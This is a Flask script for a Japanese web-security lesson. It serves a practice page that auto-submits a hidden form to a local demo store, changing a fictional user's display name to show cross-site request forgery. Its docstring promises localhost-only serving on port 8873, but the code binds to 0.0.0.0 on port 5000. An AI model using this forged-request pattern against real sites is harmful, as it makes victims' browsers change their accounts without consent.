"""第7回：CSRF の練習用「別オリジンのページ」（127.0.0.1:8873 だけに公開。自分のPCからだけ開ける）。
開いたページが、まなびストア（127.0.0.1:8871）の /profile に「表示名を CSRF-OK にする」フォームを送る。
害のない変更（架空の利用者の表示名）だけで、reset で元に戻る。
"""
from flask import Flask

app = Flask(__name__)

PAGE = """<!doctype html><html lang="ja"><meta charset="utf-8"><title>練習用の別オリジンのページ</title>
<body style="font-family:sans-serif;max-width:640px;margin:30px auto">
<h2>練習用の「別オリジンのページ」（第7回 CSRF）</h2>
<p>このページは、まなびストアの <code>/profile</code> に「表示名を <b>CSRF-OK</b> に変える」フォームを自動で送ります。
ページを開いた人が、そのつもりでなくても送られる、という実験です（練習用・架空の利用者の表示名が変わるだけ）。</p>
<p>このページの入り口：<b id="me"></b></p>
<form id="f" method="post" action="http://127.0.0.1:8871/profile">
<input type="hidden" name="display_name" value="CSRF-OK"><noscript><button>送る</button></noscript></form>
<script>document.getElementById("me").textContent=location.origin;
if(location.search!=="?stay"){setTimeout(function(){document.getElementById("f").submit()},800)}</script>
</body></html>
"""


@app.route("/")
def index():
    return PAGE


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5000)
